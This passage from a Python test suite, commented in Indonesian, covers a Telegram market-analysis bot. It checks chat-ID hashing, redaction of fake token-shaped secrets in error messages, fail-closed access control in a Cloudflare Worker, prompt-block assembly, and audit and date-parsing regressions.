    from datetime import datetime, timezone
    jarak = (akhir - datetime.strptime(tgl, "%Y-%m-%d")
             .replace(tzinfo=timezone.utc).timestamp()) / 86400
    assert 29 <= jarak <= 36, f"{jarak} hari, seharusnya sekitar 30"


def test_earnings_tanpa_kunci_tidak_mati(monkeypatch):
    """Pola kunci opsional: laporkan tidak tersedia, JANGAN mematikan analisa."""
    import earnings
    monkeypatch.delenv("FINNHUB_API_KEY", raising=False)
    data, cache, err = earnings.ambil("/stock/peers", {"symbol": "NVDA"}, "uji")
    assert data is None and err and "kosong" in err


def test_stockfund_turunan_menuntut_periode_sama():
    """Arus kas bebas menuntut arus kas operasi DAN capex dari periode yang SAMA.

    Memasangkan komponen dari periode berbeda menghasilkan angka yang terlihat wajar
    tapi salah — kelas kesalahan yang tidak pernah ketahuan dari log.
    """
    import stockfund
    assert "capex" in stockfund.METRIK
    assert "laba_kotor" in stockfund.METRIK
    assert "beban_bunga" in stockfund.METRIK



# ------------------------------------------------------------ T8: kebersihan

def test_chat_id_tidak_disimpan_polos(monkeypatch):
    """Repo ini PUBLIK. Chat ID adalah identifier akun Telegram.

    memori.py sudah menolak alamat dompet & saldo di level kode, tapi chat ID sempat lolos.
    """
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "token-uji")
    h = bot._id_chat("7525096497")
    assert h != "7525096497"
    assert not h.isdigit()
    assert len(h) == 16
    assert bot._id_chat("7525096497") == h          # deterministik dalam satu garam


def test_chat_id_bergaram(monkeypatch):
    """Tanpa garam, sha256 dari ~10 digit praktis sama dengan menyimpannya polos."""
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "token-A")
    a = bot._id_chat("7525096497")
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "token-B")
    assert bot._id_chat("7525096497") != a


def test_label_eth_terbaca_dari_gz():
    """Berkas label 1,94 MB adalah yang TERBESAR di repo dan ikut ditarik tiap checkout."""
    import investors
    import wallet
    a, b = investors.load_labels(), wallet.load_labels()
    assert len(a) > 20000, len(a)
    assert len(a) == len(b)


def test_berkas_besar_tidak_masuk_repo():
    """Penjaga agar berkas mentah 2 MB tidak diam-diam kembali."""
    import os
    assert not os.path.exists(os.path.join(AKAR, "cloud", "data", "eth_labels.json"))
    assert os.path.exists(os.path.join(AKAR, "cloud", "data", "eth_labels.json.gz"))



def test_berkas_riwayat_tidak_memuat_id_polos():
    """Penjaga CI: chat ID polos tidak boleh diam-diam kembali ke repo publik.

    Menguji BERKAS-nya, bukan fungsinya — satu run yang berjalan dengan kode lama sudah
    cukup untuk menaruh identifier akun ke dalam repo, dan itu tidak akan terlihat dari
    tes yang hanya memanggil _id_chat().
    """
    import json
    import os
    p = os.path.join(AKAR, "cloud", "data", "percakapan.json")
    if not os.path.exists(p):
        return
    with open(p, encoding="utf-8") as f:
        riwayat = json.load(f)
    polos = [str(r.get("chat")) for r in riwayat if str(r.get("chat", "")).isdigit()]
    assert not polos, f"chat ID polos di repo publik: {polos}"


# ------------------------------------------- sapuan ke-4: konkurensi & cache

def test_rapor_id_unik_dalam_detik_yang_sama(tmp_path, monkeypatch):
    """Id harus unik.

    Dengan detik saja, dua panggilan untuk aset yang sama dalam detik yang sama
    menghasilkan id IDENTIK — membuat pembaruan status di nilai() ambigu, dan janji
    "koreksi lewat entri baru yang merujuk id lama" mustahil dipenuhi.
    """
    monkeypatch.setattr(rapor, "RAPOR_PATH", str(tmp_path / "r.jsonl"))
    balasan = ("🎯 BIAS SPOT: TAHAN\nHarga $100\nInvalid $90\nTarget $120")
    ids = [rapor.catat(balasan, "BTC", "crypto") for _ in range(30)]
    assert len(set(ids)) == 30, f"hanya {len(set(ids))} id unik dari 30"


def test_sec_tickers_menyimpan_nama_bukan_hanya_cik():
    """Cache yang hanya menyimpan CIK membuat nama emiten HILANG diam-diam.

    Regresi nyata saat cache diperkenalkan: pemanggil lama mengambil nama dari respons
    yang sama, jadi setelah dialihkan ke cache kolom namanya kosong tanpa error apa pun.

    Cache-nya sudah dialihkan ke tmp untuk SELURUH sesi (lihat conftest): peta_ticker()
    menulis ulang cache begitu umurnya lewat, dan cache itu ikut ter-commit.
    """
    import sec_tickers
    assert os.environ.get("CACHE_DIR_SEC"), "cache SEC harus dialihkan selama tes"
    assert sec_tickers.CACHE_PATH.startswith(os.environ["CACHE_DIR_SEC"]),         "modulnya harus ikut teralihkan, termasuk setelah reload"
    peta, _, _err = sec_tickers.peta_ticker()
    if not peta:
        return                       # jaringan tidak tersedia: lewati
    rekam = peta.get("NVDA")
    assert rekam and rekam.get("cik") and rekam.get("nama"), rekam


# ------------------------------- sapuan ke-5: data produksi & format saham

def test_rapor_tidak_menyusut_dari_commit_sebelumnya():
    """Penjaga: catatan panggilan TIDAK BOLEH berkurang.

    Sudah terjadi DUA KALI dalam sesi ini bahwa skrip uji ad-hoc menghapus berkas data
    lalu terbawa `git add -A`: berkas cache Windows ikut ter-commit, dan rapor.jsonl
    terpangkas dari 3 entri jadi 0 sehingga tiga panggilan produksi hilang permanen.
    Rapor bersifat append-only; menyusut berarti ada yang terhapus tanpa sengaja.
    """
    import subprocess
    p = os.path.join(AKAR, "cloud", "data", "rapor.jsonl")
    if not os.path.exists(p):
        return
    with open(p, encoding="utf-8") as f:
        sekarang = sum(1 for baris in f if baris.strip().startswith("{"))
    try:
        lama = subprocess.run(["git", "show", "HEAD:cloud/data/rapor.jsonl"],
                              cwd=AKAR, capture_output=True, text=True, timeout=30)
    except Exception:
        return                                   # git tidak tersedia: lewati
    if lama.returncode != 0:
        return                                   # belum pernah di-commit
    sebelum = sum(1 for baris in lama.stdout.split(chr(10))
                  if baris.strip().startswith("{"))
    assert sekarang >= sebelum, (
        f"rapor menyusut {sebelum} -> {sekarang} entri — ada panggilan yang terhapus")


def test_audit_mengecualikan_rencana_kedua_format():
    """Judul bagian rencana BERBEDA antar prompt: analisa.md menulis "RENCANA SPOT",

    analisa_pasar.md hanya "RENCANA". Pola lama hanya mengenali yang pertama, sehingga pada
    analisa SAHAM & FOREX seluruh level turunan (entry, invalidasi, target) ikut dinilai dan
    balasan yang jujur divonis MENCURIGAKAN 83% — lalu memicu peringatan palsu ke user.
    """
    brief = "[TEKNIKAL]" + N + "close: 313.33" + N + "rsi14: 52"
    inti = ("🧮 SKOR 54/100" + N + "🎯 BIAS: TAHAN" + N +
            "Harga $313,33 · RSI harian 52" + N + N)
    rencana = ("Entry   bertahap di $300–305" + N + "Invalid $291,00" + N +
               "Target  $340,00 → $365,00" + N)
    for judul in ("🧭 RENCANA" + N, "🧭 RENCANA SPOT" + N):
        vonis = bot.audit_angka(brief, inti + judul + rencana)
        assert "BAIK" in vonis, f"{judul.strip()}: {vonis}"
        assert bot.peringatan_audit(vonis, None, "OK") is None


@pytest.mark.parametrize("baris,harap", [
    ("Target  $165,00 → $180,00 → $195,00", [165.0, 180.0, 195.0]),
    ("Target  $340,00 → $365,00", [340.0, 365.0]),
    ("Target $120", [120.0]),
    ("Target  $120 -> $140", [120.0, 140.0]),
])
def test_rapor_target_semua_format_resmi(baris, harap):
    """Target harus terbaca dari format analisa.md MAUPUN analisa_pasar.md."""
    teks = "🎯 BIAS SPOT: TAHAN" + N + "Harga $100" + N + "Invalid $90" + N + baris
    assert rapor.urai_panggilan(teks)["level_target"] == harap



def test_audit_kesegaran_tidak_ditutupi_stempel_sendiri():
    """pastikan_bertanggal() menyisipkan tanggal buatan kita SENDIRI.

    Kalau audit kesegaran berjalan sesudah itu, ia selalu melihat tanggal dan memvonis OK —
    sehingga vonis BURUK ("angka tanpa satu pun tanggal") mustahil menyala, padahal justru
    itu yang menandai jawaban dari ingatan. Bug nyata: tingkat peringatan keempat praktis
    kode mati sampai urutannya diperbaiki.
    """
    tanpa = "Harga $64.978 dengan RSI 58 dan volume 12.345 juta."
    assert "BURUK" in bot.audit_kesegaran(tanpa)
    assert "BURUK" not in bot.audit_kesegaran(bot.pastikan_bertanggal(tanpa))


def test_urutan_audit_sebelum_stempel_di_kode():
    """Penjaga urutan: audit_kesegaran harus dipanggil SEBELUM pastikan_bertanggal."""
    with open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8") as f:
        kode = f.read()
    for potong in ("kesegaran = audit_kesegaran(body, brief)",
                   "kesegaran_foto = audit_kesegaran(body)"):
        i = kode.index(potong)
        j = kode.index("pastikan_bertanggal(body)", max(0, i - 900))
        assert i < j, f"{potong}: stempel dipasang sebelum audit"



# ------------------------------- sapuan ke-6: observabilitas & penilaian saham

def test_rapor_menjelaskan_kalau_belum_bisa_dinilai(monkeypatch):
    """Panggilan yang belum punya candle baru harus MENJELASKAN DIRI, bukan diam.

    Bug nyata: panggilan saham dibuat saat bursa tutup tidak punya candle sesudahnya, dan
    nilai_satu mengembalikan None — entrinya tetap TERBUKA dengan seluruh field kosong dan
    tanpa catatan apa pun, tidak bisa dibedakan dari kegagalan penilaian sesungguhnya.
    """
    from datetime import datetime, timedelta, timezone
    lampau = datetime.now(timezone.utc) - timedelta(days=3)
    candle = [[int(lampau.timestamp() * 1000), 100.0, 100.0, 100.0, 100.0, 0]]
    monkeypatch.setattr(rapor, "_riwayat_harga", lambda a, j: (candle, None))
    entri = {"aset": "NVDA", "jenis": "saham", "bias": "AKUMULASI",
             "tanggal_utc": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M"),
             "harga_saat_panggilan": 100.0, "level_invalid": 90.0, "level_target": [120.0]}
    hasil = rapor.nilai_satu(entri)
    assert hasil is not None
    assert "belum ada candle" in hasil.get("catatan_penilaian", "")


def test_timing_per_script_tetap_dicatat():
    """Penjaga observabilitas: durasi tiap script harus dicetak.

    Timing per-script sempat HILANG saat pengumpulan data diparalelkan — padahal itulah
    yang dulu membongkar makro.py 65 detik dan stockfund.py 58 detik di runner.
    """
    with open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8") as f:
        kode = f.read()
    assert "_jalankan_terukur" in kode
    assert kode.count("pool.submit(_jalankan_terukur") >= 2, (
        "kedua pengumpul (crypto & pasar) harus memakai pembungkus terukur")



# ------------------------------------- sapuan ke-7: Worker & berkas yang di-commit

def _worker():
    with open(os.path.join(AKAR, "deploy", "cloudflare-worker.js"), encoding="utf-8") as f:
        return f.read()


def test_worker_tidak_membocorkan_chat_id():
    """Endpoint GET Worker TERBUKA tanpa autentikasi.

    Bug nyata: ia mencetak nilai ALLOWED_CHAT_IDS apa adanya — identifier akun Telegram
    yang justru repot-repot di-hash keluar dari repo publik di T8. Komentar di kodenya
    sendiri sudah menyatakan "tidak pernah nilainya", tapi barisnya melanggar itu.
    """
    js = _worker()
    assert "ALLOWED_CHAT_IDS: env.ALLOWED_CHAT_IDS ||" not in js, (
        "nilai ALLOWED_CHAT_IDS dicetak apa adanya di endpoint publik")
    assert "terisi (" in js, "seharusnya hanya melaporkan jumlahnya"


def test_worker_gagal_tertutup():
    """Daftar chat KOSONG harus menolak semua, bukan melayani semua.

    Versi lama: `if (allowed.length && ...)` — satu salah konfigurasi diam-diam membuka
    bot ke siapa pun yang menemukan webhook-nya.
    """
    js = _worker()
    assert "if (!allowed.length || !allowed.includes(chatId))" in js
    assert "if (allowed.length && !allowed.includes(chatId))" not in js


def test_berkas_besar_disimpan_terkompresi():
    """Berkas yang di-commit ikut ditarik SETIAP checkout, termasuk run yang tidak

    membutuhkannya. Peta ticker SEC ~669 KB mentah; versi .gz 180 KB.
    """
    data = os.path.join(AKAR, "cloud", "data")
    for mentah in ("eth_labels.json", "sec_tickers_cache.json"):
        assert not os.path.exists(os.path.join(data, mentah)), (
            f"{mentah} mentah tidak boleh ikut ter-commit")
        assert os.path.exists(os.path.join(data, mentah + ".gz")), (
            f"{mentah}.gz tidak ditemukan")



# ----------------------------- dilaporkan user: tanggal singkat & rencana vs posisi

@pytest.mark.parametrize("teks", [
    "9 Agustus 2026", "9 Agu 2026", "9 Ags 2026", "1 Sept 2026",
    "3 Des 2026", "17 Jul 2026", "2026-08-09", "Agustus 2026",
])
def test_tanggal_singkatan_bulan_dikenali(teks):
    """Model kerap menulis "9 Agu 2026" alih-alih nama bulan lengkap.

    Bug yang DILAPORKAN USER: tanpa singkatan di daftar bulan, tanggalnya tidak dikenali
    sehingga audit memvonis "angka TANPA satu pun tanggal" dan memunculkan peringatan
    palsu — terlihat langsung di layar user pada balasan yang jelas bertanggal.
    """
    assert bot._TGL_RE.search(teks), teks


def test_kesegaran_tidak_menyala_untuk_tanggal_singkat():
    balasan = ("🕒 Data per 9 Agu 2026, candle 4H tutup 19:00 WIB" + N + N +
               "EMA21 Daily $0,002084. RSI 4H 75,8.")
    assert "BURUK" not in bot.audit_kesegaran(balasan)
    assert bot.peringatan_audit(None, None, bot.audit_kesegaran(balasan)) is None


def test_kesegaran_tetap_menyala_kalau_benar_benar_tanpa_tanggal():
    """Menerima singkatan tidak boleh melumpuhkan deteksinya."""
    assert "BURUK" in bot.audit_kesegaran("EMA21 $0,002084. RSI 75,8. Harga $0,002683.")


@pytest.mark.parametrize("berkas", [
    "chat.md", "analisa.md", "analisa_pasar.md",
])
def test_aturan_rencana_vs_posisi_ada_di_prompt(berkas):
    """Bug yang DILAPORKAN USER: "kalo buy di $X bagaimana menurutmu?" dijawab seolah

    posisinya sudah ada ("entry kamu sekarang profit tipis", "Sudah pegang: TAHAN"),
    padahal user baru HENDAK membeli. Kata pengandaian berarti RENCANA, bukan kepemilikan.
    """
    with open(os.path.join(AKAR, "cloud", "prompts", berkas), encoding="utf-8") as f:
        isi = f.read()
    assert "RENCANA vs POSISI" in isi
    assert "Belum punya" in isi



# --------------------------- sapuan ke-9: regresi pada yang baru saja diubah

@pytest.mark.parametrize("pesan,harap", [
    # yang SAH harus tetap terdeteksi
    ("kalo buy pump di 0.0026 gimana?", ("crypto", "PUMP")),
    ("beli sol sekarang?", ("crypto", "SOL")),
    ("masuk ondo di 0.85?", ("crypto", "ONDO")),
    ("jual saham nvda sekarang?", ("saham", "NVDA")),
    ("beli emas di 4300 gimana?", ("forex", "GC=F")),
    # kata biasa setelah kata kerja transaksi BUKAN nama aset
    ("beli banyak nggak ya", (None, None)),
    ("entry lagi di harga berapa?", (None, None)),
    ("buy the dip gimana?", (None, None)),
    ("jual sebagian dulu", (None, None)),
    ("beli lagi besok aja", (None, None)),
    ("masuk sekarang atau tunggu?", (None, None)),
])
def test_aset_transaksi_tidak_salah_tangkap(pesan, harap):
    """Regresi yang KUPERKENALKAN SENDIRI di sapuan ke-8.

    Pola "buy <TOKEN>" membuat "beli banyak" terbaca sebagai koin BANYAK, "entry lagi"
    jadi koin LAGI, dan "buy the dip" jadi koin THE — bot lalu mengumpulkan data untuk
    aset yang tidak ada. Kelas kesalahan yang persis sama dengan "analisa koin pump"
    yang dulu sudah diperbaiki, muncul kembali di tempat baru.
    """
    assert bot.aset_dari_pesan(pesan) == harap


def test_tidak_mengulang_kalau_semua_sumber_gagal():
    """Keluaran tipis karena ASET TIDAK ADA tidak akan membaik dengan diulang.

    Satu salah ketik ticker sempat memakan 40,3 detik dari jatah 300 detik, hanya untuk
    mengulang sesuatu yang pasti gagal lagi. Rate limit biasanya menyisakan sebagian
    sumber; seluruh sumber gagal sekaligus adalah ciri aset yang memang tidak ada.
    """
    gagal = ('{"timeframes": {"1d": {"error": "gagal ambil candle harian: '
             'binance: URLError; kraken: URLError; coinbase: URLError; okx: RuntimeError"}}}')
    assert bot._SEMUA_SUMBER_GAGAL.search(gagal)
    # keluaran normal TIDAK boleh ikut tertandai
    assert not bot._SEMUA_SUMBER_GAGAL.search('{"close": 148.2, "rsi14": 58}')



# ------------------------- sapuan ke-10: struktur blok & pertumbuhan prompt

def test_semua_blok_chat_terbentuk_utuh():
    """Penjaga STRUKTUR: tiap pembuka BLOK harus punya penutupnya sendiri.

    Bug nyata: satu penutup salah tempat membuat blok rencana-posisi MENELAN blok
    berikutnya, sehingga peta-korelasi tidak pernah terbentuk dan isinya ikut dimuat
    untuk SETIAP pesan — termasuk sapaan. Kegagalannya sunyi: promptnya tetap sah,
    hanya jadi jauh lebih boros tanpa ada yang error.
    """
    with open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8") as f:
        teks = f.read()
    pembuka = teks.count("<!-- BLOK:")
    penutup = teks.count("<!-- /BLOK -->")
    terbentuk = len(bot._BLOK_RE.findall(teks))
    assert pembuka == penutup, f"{pembuka} pembuka vs {penutup} penutup"
    assert terbentuk == pembuka, f"hanya {terbentuk} dari {pembuka} blok terbentuk"


def test_sapaan_tidak_memuat_aturan_pasar():
    """Sapaan tidak butuh peta tool, mode pendapat, maupun aturan transaksi.

    Penghematan T3/T4 sempat tergerus tanpa disadari: "halo" naik dari 15.229 menjadi
    20.221 karakter karena bagian yang ditambahkan belakangan semuanya masuk INTI.
    """
    p = bot.build_chat_prompt("halo")
    for bagian in ("PETA KORELASI", "MODE PENDAPAT", "RENCANA vs POSISI"):
        assert bagian not in p, f"{bagian} tidak seharusnya dimuat untuk sapaan"
    assert len(p) < 18000, f"prompt sapaan {len(p)} kar — terlalu boros"


@pytest.mark.parametrize("pesan,bagian", [
    ("kalo buy pump di 0.0026 gimana?", "RENCANA vs POSISI"),
    ("worth nggak hold sol sekarang?", "RENCANA vs POSISI"),
    ("apa dampaknya ke harga gold?", "PETA KORELASI"),
    ("jadi gambaranmu bagaimana?", "MODE PENDAPAT"),
])
def test_bagian_dimuat_saat_relevan(pesan, bagian):
    """Menghemat tidak boleh berarti kehilangan aturan saat benar-benar dibutuhkan."""
    assert bagian in bot.build_chat_prompt(pesan)


@pytest.mark.parametrize("pesan", ["kalo buy pump di 0.0026", "mau sell sekarang",
                                   "worth hold nggak"])
def test_kosakata_transaksi_inggris_dikenali(pesan):
    """buy/sell/hold sempat tidak ada di kosakata pasar, padahal lazim dipakai."""
    assert bot._PASAR_UMUM.search(pesan.lower()), pesan



def test_petunjuk_jenis_aset_mencegah_muat_semua():
    """Kalimat transaksi sering tidak memakai satu pun kosakata rumpun.

    "kalo buy pump di 0.0026" menyentuh kosakata pasar lewat kata "buy", tapi tidak
    menyebut koin/token/saham/forex — sehingga gagal-aman memuat SEMUA blok (42 rb
    karakter) padahal jenis asetnya jelas crypto dan sudah dikenali dari pesannya.
    """
    # Dibandingkan pada tingkat rakit_chat, bukan build_chat_prompt: yang diukur adalah
    # pemilihan BLOK. build_chat_prompt ikut menempelkan berkas peran, jadi panjangnya
    # bergerak setiap aturan kalibrasi berubah dan perbandingannya jadi tidak setara.
    pesan = "kalo buy pump di 0.0026 gimana?"
    teks = _muat_chat_md()
    dengan = bot.rakit_chat(teks, pesan, bot.aset_dari_pesan(pesan)[0])
    semua = len(bot.rakit_chat(teks, "menurutmu pasar gimana"))
    assert len(dengan) < semua, "petunjuk jenis aset tidak dipakai"
    assert "RENCANA vs POSISI" in dengan, "aturan transaksi tetap harus ikut"


def test_gagal_aman_masih_utuh_tanpa_petunjuk():
    """Tanpa aset maupun rumpun, jaringnya menebak crypto — bukan memuat semuanya, dan
    bukan pula membiarkan pesan pasar lewat tanpa aturan sama sekali."""
    teks = _muat_chat_md()
    hasil = bot.rakit_chat(teks, "menurutmu pasar gimana", None)
    semua = [n for n, _, _ in bot._BLOK_RE.findall(teks)]
    aktif = _blok_aktif(hasil, semua, teks)
    assert aktif and len(aktif) < len(semua), f"{len(aktif)} dari {len(semua)}"
    # Rumpun lain TIDAK boleh ikut terseret oleh tebakan ini.
    for asing in ("gold", "telegram-riset", "fase-bulan", "gaya-mentor"):
        assert asing not in aktif, asing



# --------------------- sapuan ke-11: riwayat, foto, dan boilerplate di ekor

def test_peringatan_audit_tidak_mendorong_kesimpulan_keluar_riwayat():
    """Disclaimer & peringatan audit memakan jatah EKOR potongan riwayat.

    Regresi nyata: sejak peringatan audit ditambahkan (T1a), blok KESIMPULAN terdorong
    keluar dari potongan yang disimpan — padahal mempertahankan kesimpulan itulah alasan
    potongan dua-ujung ini dibuat. Keduanya identik di setiap balasan, jadi tidak menambah
    konteks apa pun saat dibaca ulang.
    """
    inti = ("🧮 SKOR 58/100" + N + "🎯 BIAS SPOT: TAHAN" + N + ("x" * 700) + N +
            "✅ KESIMPULAN" + N + "Belum punya : TUNGGU DULU" + N +
            "Sudah pegang: TAHAN — selama close di atas EMA21 $148,20" + N)
    disc = "⚠️ Riset pasar berbasis data, bukan saran keuangan."
    dengan = bot.sisipkan_peringatan(
        inti + disc, "⚠️ Sebagian angka di atas tidak bisa kulacak ke data mentah.")
    p = bot._potong_balasan(dengan)
    assert "KESIMPULAN" in p, p[-200:]
    assert "148,20" in p
    assert "SKOR 58" in p              # ujung awal juga tetap ada


def test_buang_ekor_hanya_di_ujung():
    """Bagian RISIKO di TENGAH balasan memakai ⚠️ juga — jangan ikut terbuang."""
    teks = ("Isi analisa" + N + "⚠️ RISIKO" + N + "• unlock besar pekan depan" + N +
            "✅ KESIMPULAN" + N + "TUNGGU DULU" + N + "⚠️ Bukan saran keuangan.")
    hasil = bot._buang_ekor_boilerplate(teks)
    assert "⚠️ RISIKO" in hasil
    assert "unlock besar" in hasil
    assert "Bukan saran keuangan" not in hasil


def test_foto_punya_aturan_rencana_vs_posisi():
    """Mengirim chart lalu bertanya "kalau saya masuk di sini?" adalah hal paling wajar

    di mode foto — tapi aturannya sempat hanya ada di chat.md dan kedua prompt analisa.
    """
    with open(os.path.join(AKAR, "cloud", "prompts", "foto.md"), encoding="utf-8") as f:
        isi = f.read()
    assert "RENCANA vs POSISI" in isi
    assert "Belum punya" in isi


@pytest.mark.parametrize("berkas", [
    "chat.md", "analisa.md", "analisa_pasar.md", "foto.md", "narasi.md",
    "analisa_sumber.md",
])
def test_pagar_kode_prompt_seimbang(berkas):
    """Pagar ``` yang tidak tertutup membuat SELURUH teks sesudahnya terbaca sebagai

    contoh kode, bukan aturan — kegagalan sunyi yang tidak memunculkan error apa pun.
    """
    with open(os.path.join(AKAR, "cloud", "prompts", berkas), encoding="utf-8") as f:
        isi = f.read()
    assert isi.count("```") % 2 == 0, f"{berkas}: pagar kode ganjil"



# ------------------------ sapuan ke-12: pesan gagal & kebocoran ke Telegram

@pytest.mark.parametrize("teks", [
    "gagal auth: bot1234567890:AbCdEfGhIjKlMnOpQrStUvWxYz012345",
    "fatal: ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456",
    "OPENAI_API_KEY=sk-proj-AbCdEfGhIjKlMnOpQrStUvWx",
])
def test_rahasia_tidak_ikut_terkirim(teks):
    """Pesan gagal kadang membawa potongan konfigurasi.

    Repo ini publik dan chat ID pun sengaja di-hash, jadi membocorkan token lewat pesan
    error ke Telegram akan membatalkan kehati-hatian itu.
    """
    assert "[dirahasiakan]" in bot.tanpa_rahasia(teks)


@pytest.mark.parametrize("teks", [
    "https://www.clevelandfed.org/-/media/files/webcharts/inflationnowcasting/nowcast_month.json",
    "alamat kontrak 0x742d35Cc6634C0532925a3b844Bc454e4438f44e",
    "Harga BTC $64.978 dengan RSI 58 pada 10 Agustus 2026",
    "EMA13/EMA21/EMA33/EMA50/EMA100/EMA200 semuanya searah naik",
])
def test_penyaring_rahasia_tidak_salah_sasar(teks):
    """Penyaring yang kelewat galak akan merusak isi analisa yang sah."""
    assert bot.tanpa_rahasia(teks) == teks


def test_pesan_gagal_tidak_memuat_stderr_mentah():
    """Dulu sampai 1.500 karakter stderr dikirim apa adanya ke Telegram — tidak terbaca

    oleh user, dan berpotensi membawa token, path, atau isi konfigurasi. Detail lengkap
    tetap masuk log Actions, yang memang tempatnya.
    """
    with open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8") as f:
        kode = f.read()
    assert "result.stderr or result.stdout or '')[-1500:]}\"" not in kode
    assert "Detailnya ada di log Actions" in kode



# ---------------------- sapuan ke-13: pengiriman pesan (pecah, saring, kosong)

def test_rahasia_terbelah_batas_potongan_tetap_tersaring(monkeypatch):
    """Regresi yang KUPERKENALKAN SENDIRI di sapuan ke-12.

    Penyaring dipasang per-potongan, sehingga token yang kebetulan terbelah di batas
    3.900 karakter lolos: kedua belahannya tampak seperti teks biasa dan tidak cocok pola
    apa pun, padahal begitu digabung kembali di layar user token itu utuh.
    """
    token = "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456"
    isi = "x" * (3900 - len(token) // 2) + token + "y" * 100
    terkirim = []
    monkeypatch.setattr(bot, "tg_api",
                        lambda tok, m, p: (terkirim.append(p["text"]), {"ok": True})[1])
    bot.send_message("T", "1", isi)
    gabung = "".join(terkirim)
    assert token not in gabung, "token utuh setelah potongan disatukan kembali"
    assert "[dirahasiakan]" in gabung


def test_teks_panjang_biasa_tidak_rusak_saat_dipecah(monkeypatch):
    """Menyaring sebelum memecah tidak boleh mengubah isi yang sah."""
    normal = "Harga BTC $64.978. " * 400
    terkirim = []
    monkeypatch.setattr(bot, "tg_api",
                        lambda tok, m, p: (terkirim.append(p["text"]), {"ok": True})[1])
    assert bot.send_message("T", "1", normal) is True
    assert "".join(terkirim) == normal


@pytest.mark.parametrize("teks", ["", None, "   ", N + N])
def test_teks_kosong_tidak_mengaku_berhasil(teks, monkeypatch):
    """Perulangan pemecah tidak berjalan untuk teks kosong, sehingga fungsi ini dulu

    mengembalikan True padahal tak satu pun pesan dikirim — kebalikan dari janji
    docstring-nya, dan pemanggil lalu mencatat "TERKIRIM" ke log.
    """
    terkirim = []
    monkeypatch.setattr(bot, "tg_api",
                        lambda tok, m, p: (terkirim.append(p["text"]), {"ok": True})[1])
    assert bot.send_message("T", "1", teks) is False
    assert not terkirim



def test_daemon_bongkar_sesuai_arity_actionable_messages():
    """bot_daemon.py harus membongkar sebanyak nilai yang dikembalikan.

    Regresi nyata: actionable_messages berubah dari 3 jadi 4 nilai saat dukungan foto
    ditambahkan, tapi bot_daemon.py tetap membongkar 3 -> ValueError pada SETIAP pesan.
    Tidak pernah ketahuan karena produksi memakai webhook, bukan daemon.
    """
    upd = [{"update_id": 1, "message": {"chat": {"id": "9"}, "text": "halo"}}]
    arity = len(bot.actionable_messages(upd, {"9"})[0])

    sumber = open(os.path.join(AKAR, "cloud", "bot_daemon.py"), encoding="utf-8").read()
    m = re.search(r"for\s+(.+?)\s+in\s+actionable_messages\(", sumber)
    assert m, "pola pembongkaran actionable_messages tidak ditemukan di bot_daemon.py"
    assert len(m.group(1).split(",")) == arity, (
        f"bot_daemon.py membongkar {len(m.group(1).split(','))} nilai, "
        f"actionable_messages mengembalikan {arity}")


def test_daemon_meneruskan_foto_ke_process():
    """Foto tidak boleh hilang diam-diam di jalur daemon."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_daemon.py"), encoding="utf-8").read()
    m = re.search(r"process\(token,\s*chat_id,\s*text([^)]*)\)", sumber)
    assert m, "panggilan process() tidak ditemukan di bot_daemon.py"
    assert m.group(1).strip(), "bot_daemon.py memanggil process() tanpa meneruskan foto"


_PESAN_PASAR_TANPA_KOSAKATA_UMUM = [
    "apabila dilihat di timeframe weekly, masih possible turun sampai range 55k-58k",
    "btc masih bisa turun ke 55k?",
    "di timeframe weekly gimana",
    "ema21 nya udah ketembus belum",
]


@pytest.mark.parametrize("pesan", _PESAN_PASAR_TANPA_KOSAKATA_UMUM)
def test_aturan_kalibrasi_ikut_pada_pertanyaan_pasar(pesan):
    """Pertanyaan pasar WAJIB membawa inti.md, walau tak menyentuh kosakata _PASAR_UMUM.

    Regresi nyata: gerbang peran memakai _PASAR_UMUM sedangkan bobot_chat memakai
    _PASAR_UMUM ATAU _TEKNIKAL_RE. Pesan "di timeframe weekly masih possible turun
    sampai 55k-58k" dinilai "pertanyaan pasar spesifik" oleh bobot_chat, tapi dijawab
    TANPA aturan konfluensi palsu, base rate, skenario, maupun daftar bias.
    """
    p = bot.build_chat_prompt(pesan, "", None)
    assert "kategori independen" in p, f"aturan konfluensi hilang: {pesan}"
    assert "HIPOTESIS DARI USER" in p, f"aturan uji-hipotesis hilang: {pesan}"


@pytest.mark.parametrize("pesan", ["halo", "apa itu RAG?", "apa itu RSI?", "makasih ya"])
def test_sapaan_dan_konseptual_tetap_ramping(pesan):
    """Penyempitan gerbang tidak boleh menyeret berkas peran ke sapaan / tanya konsep."""
    assert not bot.pesan_pasar(pesan)
    assert "kategori independen" not in bot.build_chat_prompt(pesan, "", None)


def test_gerbang_peran_sejalan_dengan_bobot_chat():
    """Dua ambang untuk satu keputusan adalah sumber bug ini — jangan melenceng lagi.

    Apa pun yang dinilai SEDANG/BERAT oleh bobot_chat harus membawa aturan kalibrasi.
    """
    contoh = _PESAN_PASAR_TANPA_KOSAKATA_UMUM + [
        "kalo buy di 0.002551 bagaimana menurutmu?",
        "prospek sol gimana",
        "bandingkan btc dan eth secara detail",
    ]
    for pesan in contoh:
        tingkat = bot.bobot_chat(pesan, False)[3]
        if tingkat.startswith(("SEDANG", "BERAT")):
            assert bot.pesan_pasar(pesan), (
                f"bobot_chat bilang {tingkat} tapi pesan_pasar() menolak: {pesan}")


def test_aturan_uji_hipotesis_ada_di_inti():
    """Menjawab 'ya' lalu mengumpulkan level di sekitar angka user adalah pembenaran,
    bukan analisa. Aturannya harus tetap ada beserta ketiga kewajibannya."""
    teks = open(os.path.join(AKAR, "cloud", "prompts", "peran", "inti.md"),
                encoding="utf-8").read()
    assert "HIPOTESIS DARI USER" in teks
    for wajib in ("Alternatif yang setara", "Syarat pembatal", "KATEGORI yang mendukung"):
        assert wajib in teks, f"bagian '{wajib}' hilang dari aturan uji-hipotesis"


@pytest.mark.parametrize("pesan,harap", [
    ("solana berpotensi naik sampai $200?", 200.0),
    ("btc bisa ke 55k dalam sebulan?", 55000.0),
    ("emas target 4.000 tahun ini", 4000.0),
    ("sol naik ke 0,002551 gimana", 0.002551),
    ("prospek eth minggu ini", None),
